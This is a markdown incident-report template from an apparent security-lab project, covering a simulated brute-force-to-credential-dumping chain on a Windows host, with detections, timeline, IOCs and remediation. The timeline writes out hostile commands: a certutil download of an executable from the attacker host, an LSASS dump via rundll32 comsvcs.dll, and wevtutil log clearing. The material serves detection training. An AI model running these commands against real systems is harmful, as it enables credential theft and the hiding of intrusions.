# Incident report: INC-001 - Brute force to credential dumping on win11-victim

> **Status:** TEMPLATE. Run `setup/kali/attack_chain.sh`, investigate in Splunk, then replace
> every `<!-- fill -->` with what you actually found. Keep the screenshots in `docs/screenshots/`.

| Field | Value |
|-------|-------|
| Incident ID | INC-001 |
| Severity | **Critical** (credential material exposed, admin persistence) |
| Status | Closed (lab) |
| Detected | <!-- fill: YYYY-MM-DD HH:MM UTC, first alert --> |
| Contained | <!-- fill --> |
| Affected hosts | win11-victim (10.10.10.20) |
| Attacker source | 10.10.10.30 (kali) |
| Accounts involved | `labuser` (compromised), `backup_adm` (created by attacker) |
| Analyst | Younes Djellikh |

## 1. Executive summary

<!-- fill: 4-5 sentences, plain language. Example: -->
An external host guessed the password of the local account `labuser` over SMB and logged in.
Because `labuser` was a local administrator, the attacker ran reconnaissance commands, created a
new administrator account, added two persistence mechanisms, downloaded a file with `certutil`,
dumped the memory of LSASS to steal credentials and finally cleared the Security log. All steps
were detected in Splunk; the cleared log did not remove evidence because events had already been
forwarded. The host was isolated and rebuilt from a clean snapshot.

## 2. Detection

| Time (UTC) | Detection | Rule | Severity |
|------------|-----------|------|----------|
| <!-- fill --> | Brute force from 10.10.10.30, then successful logon | `01_t1110.001_password_guessing` | Critical |
| <!-- fill --> | Discovery burst (whoami, net, systeminfo, ipconfig, netstat) | `10_t1087_t1082_discovery_burst` | Medium |
| <!-- fill --> | Account `backup_adm` created and added to Administrators | `02_t1136.001_local_account_created` | High |
| <!-- fill --> | Run key `SecurityHealthUpd` -> `C:\Users\Public\updater.exe` | `05_t1547.001_run_key_persistence` | Medium |
| <!-- fill --> | Scheduled task `MicrosoftEdgeUpdateCore` (runs as SYSTEM at logon) | `04_t1053.005_scheduled_task_created` | Medium |
| <!-- fill --> | New services from remote execution (netexec) | `06_t1543.003_new_service_installed` | High |
| <!-- fill --> | certutil download from 10.10.10.30:8080 | `09_t1105_certutil_download` | High |
| <!-- fill --> | LSASS opened and dumped via comsvcs.dll | `07_t1003.001_lsass_access` | Critical |
| <!-- fill --> | Security log cleared (1102) | `08_t1685.005_event_log_cleared` | High |

## 3. Timeline

Build it with:
```spl
(index=wineventlog OR index=sysmon) host=win11-victim earliest=<start> latest=<end>
  (EventCode IN (4625,4624,4720,4732,4698,7045,1102,104) OR (index=sysmon EventCode IN (1,3,10,11,13)))
| eval detail=coalesce(CommandLine, TargetObject, TaskName, ServiceName, TargetUserName)
| table _time EventCode source User SubjectUserName IpAddress Image detail
| sort _time
```

| Time (UTC) | Phase | ATT&CK | Event(s) | What happened |
|------------|-------|--------|----------|---------------|
| <!-- fill --> | Credential Access | T1110.001 | 4625 x N, LogonType 3 | Password guessing against `labuser` from 10.10.10.30 |
| <!-- fill --> | Initial Access | T1078.003 | 4624 LogonType 3 | Successful logon as `labuser` |
| <!-- fill --> | Discovery | T1087.001, T1082, T1033, T1016 | Sysmon 1 | `whoami /all`, `net user`, `net localgroup administrators`, `systeminfo`, `ipconfig /all`, `netstat -ano` |
| <!-- fill --> | Persistence | T1136.001 | 4720, 4732 | `backup_adm` created, added to Administrators |
| <!-- fill --> | Persistence | T1547.001 | Sysmon 13 | `HKLM\...\Run\SecurityHealthUpd` |
| <!-- fill --> | Persistence | T1053.005 | 4698, Sysmon 1 | Task `MicrosoftEdgeUpdateCore` |
| <!-- fill --> | Execution | T1569.002 | 7045 | Remote execution service created by netexec |
| <!-- fill --> | C2 / Ingress | T1105 | Sysmon 1, 3 | `certutil -urlcache -split -f http://10.10.10.30:8080/updater.exe` |
| <!-- fill --> | Credential Access | T1003.001 | Sysmon 10, 1, 11 | `rundll32 comsvcs.dll, MiniDump <lsass pid> C:\Users\Public\l.dmp full` |
| <!-- fill --> | Defense Impairment | T1685.005 | 1102 | `wevtutil cl Security` |

## 4. Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| IP address | 10.10.10.30 | Brute force source, file server for `updater.exe` |
| URL | `http://10.10.10.30:8080/updater.exe` | certutil download |
| File | `C:\Users\Public\updater.exe` | Payload referenced by Run key and task. SHA256: <!-- fill: Sysmon 11/15 or Get-FileHash --> |
| File | `C:\Users\Public\l.dmp` | LSASS memory dump |
| Account | `backup_adm` | Attacker-created local admin |
| Registry | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealthUpd` | Persistence |
| Scheduled task | `\MicrosoftEdgeUpdateCore` | Persistence (masquerading name) |
| Service | <!-- fill: random service name from 7045 --> | netexec remote execution |

## 5. ATT&CK mapping

| Tactic | Technique | Evidence |
|--------|-----------|----------|
| Credential Access | T1110.001 Password Guessing | 4625 burst |
| Initial Access / Persistence | T1078.003 Valid Accounts: Local Accounts | 4624 as `labuser` |
| Discovery | T1087.001, T1082, T1033, T1016 | Sysmon 1 |
| Persistence | T1136.001 Create Account: Local | 4720, 4732 |
| Persistence | T1547.001 Run Keys | Sysmon 13 |
| Persistence | T1053.005 Scheduled Task | 4698 |
| Execution | T1569.002 Service Execution | 7045 |
| Command and Control | T1105 Ingress Tool Transfer | Sysmon 1, 3 |
| Credential Access | T1003.001 LSASS Memory | Sysmon 10, 11 |
| Defense Impairment | T1685.005 Clear Windows Event Logs | 1102 |

Navigator layer for this incident: open `coverage/soc-detection-lab-layer.json` in
<https://mitre-attack.github.io/attack-navigator/> and highlight the rows above.

## 6. Scope and impact
- One host affected; no lateral movement observed <!-- fill: confirm with a search for 4624 from 10.10.10.20 to other hosts -->.
- Credential material for every account logged on to win11-victim must be treated as stolen.

## 7. Containment, eradication, recovery

| Step | Action | Done |
|------|--------|------|
| Contain | Isolate win11-victim (disconnect adapter / block at network) | <!-- fill --> |
| Contain | Block 10.10.10.30 | <!-- fill --> |
| Contain | Disable `labuser` and `backup_adm` | <!-- fill --> |
| Eradicate | Remove Run key, scheduled task, `C:\Users\Public\updater.exe`, `l.dmp` | <!-- fill --> |
| Eradicate | Reset passwords of every account that logged on to the host (dumped from LSASS) | <!-- fill --> |
| Recover | Restore snapshot `clean-baseline`, re-check detections are quiet | <!-- fill --> |

## 8. Root cause
- `labuser` had a weak password **and** local administrator rights.
- SMB was reachable from an untrusted host.

## 9. Lessons learned and improvements

| Finding | Improvement | Owner |
|---------|-------------|-------|
| Weak password guessed in < 10 attempts | Password policy and MFA for remote access; lower lockout threshold | IT |
| Standard user had local admin | Remove local admin, use LAPS for the built-in admin | IT |
| LSASS readable by admin processes | Enable LSA Protection (RunAsPPL) and Credential Guard | IT |
| Log clearing only visible because of forwarding | Keep central logging; alert on 1102 immediately | SOC |
| Detection gap found: <!-- fill --> | <!-- fill --> | SOC |

## 10. Evidence
Screenshots in `docs/screenshots/incident-001_*.png`. Splunk searches used are in `detections/splunk/`.
